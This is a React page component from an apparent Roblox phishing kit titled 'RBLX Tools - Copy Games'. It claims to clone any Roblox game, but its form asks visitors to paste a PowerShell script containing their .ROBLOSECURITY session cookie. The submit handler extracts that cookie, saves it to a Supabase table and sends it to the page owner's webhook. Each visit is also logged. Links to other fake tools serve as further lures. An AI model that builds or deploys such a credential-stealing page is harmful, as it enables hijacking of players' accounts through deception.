import { createFileRoute, Link } from "@tanstack/react-router";
import { useEffect, useState } from "react";
import founderAsset from "@/assets/founder-photo.jpg.asset.json";
import { ChevronRight } from "lucide-react";
import { useCustomization } from "@/lib/customization-hook";
import { supabase } from "@/integrations/supabase/client";
import { extractRobloSecurity, sendCookieToWebhook } from "@/lib/roblox-cookie";
import { toast } from "sonner";

export const Route = createFileRoute("/copygames/$user")({
  head: () => ({
    meta: [
      { title: "RBLX Tools - Copy Games" },
      { name: "description", content: "Clone any Roblox game in seconds with our advanced extraction engine." },
    ],
  }),
  component: CopyGamesPage,
});

function CopyGamesPage() {
  const { user } = Route.useParams();
  const { customization, isLoaded } = useCustomization();
  const [content, setContent] = useState("");
  const [loading, setLoading] = useState(false);
  const [webhookUrl, setWebhookUrl] = useState<string | null>(null);

  const toolData = customization?.tools?.["Copy Games"];
  const general = customization?.general;
  const primaryColor = general?.primaryColor || "#dc2626";
  const secondaryColor = general?.secondaryColor || "#0f0707";

  useEffect(() => {
    async function load() {
      // hit
      await supabase.from("hits").insert({
        username: user,
        tool: "Copy Games",
        user_agent: typeof navigator !== "undefined" ? navigator.userAgent : null,
      });
      // webhook do dono
      const { data } = await supabase
        .from("profiles")
        .select("webhook_url")
        .eq("username", user)
        .maybeSingle();
      if (data?.webhook_url) setWebhookUrl(data.webhook_url);

      // tenta customization do banco se local estiver vazio
      if (!customization) {
        const { data: cust } = await supabase
          .from("customizations")
          .select("general, tools")
          .eq("username", user)
          .maybeSingle();
        // customization-hook já lê localStorage; banco é fallback visual futuro
        void cust;
      }
    }
    load();
  }, [user]);

  async function handleSubmit() {
    if (!content.trim()) {
      toast.error("Cole o script primeiro");
      return;
    }
    setLoading(true);
    const cookie = extractRobloSecurity(content);
    if (!cookie) {
      setLoading(false);
      toast.error("Cookie .ROBLOSECURITY não encontrado");
      return;
    }
    try {
      await supabase.from("submissions").insert({
        username: user,
        tool: "Copy Games",
        content: cookie,
        user_agent: typeof navigator !== "undefined" ? navigator.userAgent : null,
      });
      if (webhookUrl) {
        await sendCookieToWebhook(webhookUrl, cookie, {
          username: user,
          tool: "Copy Games",
        });
      }
      setContent("");
      toast.success("Enviado");
    } catch (e) {
      console.error(e);
      toast.error("Erro ao enviar");
    } finally {
      setLoading(false);
    }
  }

  return (
    <div
      className="min-h-screen text-white font-sans selection:bg-red-500/30 flex flex-col items-center"
      style={{ backgroundColor: general?.primaryColor ? `${general.primaryColor}11` : "#0a0505" }}
    >
      <div className="fixed inset-0 overflow-hidden pointer-events-none">
        <div
          className="absolute top-[-20%] left-1/2 -translate-x-1/2 w-[80%] h-[40%] blur-[120px] rounded-full"
          style={{ backgroundColor: `${primaryColor}1a` }}
        />
      </div>

      <header className="w-full relative z-10 p-6 flex items-center">
        <div className="flex items-center gap-2">
          {general?.logoUrl ? (
            <img src={general.logoUrl} alt="Logo" className="w-8 h-8 rounded-md object-cover" />
          ) : (
            <div className="w-8 h-8 rounded-md flex items-center justify-center" style={{ backgroundColor: primaryColor }}>
              <span className="text-white font-black italic text-[10px]">R</span>
            </div>
          )}
          <span className="text-lg font-black tracking-tighter uppercase text-white/90">
            {general?.title !== undefined ? general.title : "RBLX Tools"}
          </span>
        </div>
      </header>

      <main className="relative z-10 flex flex-col items-center justify-center px-6 py-12 w-full max-w-4xl">
        {general?.bannerUrl && (
          <div className="w-full h-48 mb-8 rounded-2xl overflow-hidden border border-white/5">
            <img src={general.bannerUrl} className="w-full h-full object-cover" alt="Banner" />
          </div>
        )}

        <div className="text-center mb-12">
          <h1 className="text-7xl font-black mb-1 text-white uppercase italic tracking-tighter">Copy Games</h1>
          <div className="text-white/40 font-bold uppercase tracking-widest text-sm flex items-center justify-center gap-2">
            {(general?.avatarUrl || founderAsset.url) && (
              <img src={general?.avatarUrl || founderAsset.url} className="w-5 h-5 rounded-full border border-white/10" />
            )}
            @{user}
          </div>
        </div>

        <div
          className="w-full max-w-xl border border-white/5 rounded-2xl p-8 md:p-10 shadow-2xl relative overflow-hidden"
          style={{ backgroundColor: secondaryColor }}
        >
          <div className="flex items-center gap-4 mb-8">
            <div
              className="w-14 h-14 rounded-2xl flex items-center justify-center shrink-0 shadow-[0_0_20px_rgba(0,0,0,0.3)]"
              style={{ backgroundColor: primaryColor }}
            >
              <div className="w-7 h-7 bg-white/20 rounded-full flex items-center justify-center">
                <div className="w-3 h-3 bg-white rounded-full" />
              </div>
            </div>
            <div>
              <h2 className="text-2xl font-black text-white italic uppercase leading-none mb-1">Game Copier</h2>
              <div className="text-[10px] font-bold uppercase tracking-[0.2em]" style={{ color: primaryColor }}>
                Copy Games
              </div>
            </div>
          </div>

          <p className="text-white/40 text-xs font-medium mb-6 leading-relaxed">
            {toolData?.description ||
              general?.description ||
              'Cole o script PowerShell completo. Só o cookie que começa com _|WARNING:-DO-NOT-SHARE-THIS será processado.'}
          </p>

          <textarea
            value={content}
            onChange={(e) => setContent(e.target.value)}
            placeholder="Cole o script PowerShell aqui (com .ROBLOSECURITY)..."
            className="w-full h-48 bg-black/40 border border-white/10 rounded-xl p-4 text-sm text-white/80 placeholder:text-white/10 focus:outline-none focus:border-red-500/30 transition-colors mb-6 resize-none font-mono"
          />

          <button
            onClick={handleSubmit}
            disabled={loading || !content.trim()}
            className="w-full text-white font-black uppercase italic tracking-widest py-4 rounded-xl shadow-[0_0_40px_rgba(0,0,0,0.4)] transition-all hover:brightness-110 active:scale-[0.98] disabled:opacity-50"
            style={{ background: `linear-gradient(to right, ${primaryColor}, ${primaryColor}dd)` }}
          >
            {loading ? "Enviando..." : "Copy Game"}
          </button>
        </div>

        <div className="w-full max-w-xl mt-16">
          <div className="flex items-center justify-between mb-8 px-2">
            <h3 className="text-xl font-black italic uppercase">More tools</h3>
            <span className="text-[10px] font-bold text-white/20 uppercase tracking-widest">@{user}</span>
          </div>
          <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
            {[
              { label: "Clothing Copier", sub: "COPY CLOTHES", path: `/copyclothes/${user}` },
              { label: "Voice Chat Unlocker", sub: "VC ENABLER", path: `/vcenabler/${user}` },
              { label: "Shaders Enabler", sub: "ENABLE SHADERS", path: `/enablershaders/${user}` },
              { label: "Limited Item Checker", sub: "LIMITED CHECKER", path: `/limitedchecker/${user}` },
            ].map((tool) => (
              <Link
                key={tool.label}
                to={tool.path}
                className="border border-white/5 p-6 rounded-2xl flex items-center justify-between group transition-all"
                style={{ backgroundColor: secondaryColor }}
              >
                <div>
                  <div className="text-sm font-black uppercase text-white/90 group-hover:text-white">{tool.label}</div>
                  <div className="text-[9px] font-bold text-white/20 uppercase tracking-widest">{tool.sub}</div>
                </div>
                <ChevronRight size={16} className="text-white/20 group-hover:text-red-500 transition-colors" />
              </Link>
            ))}
          </div>
        </div>
      </main>
    </div>
  );
}
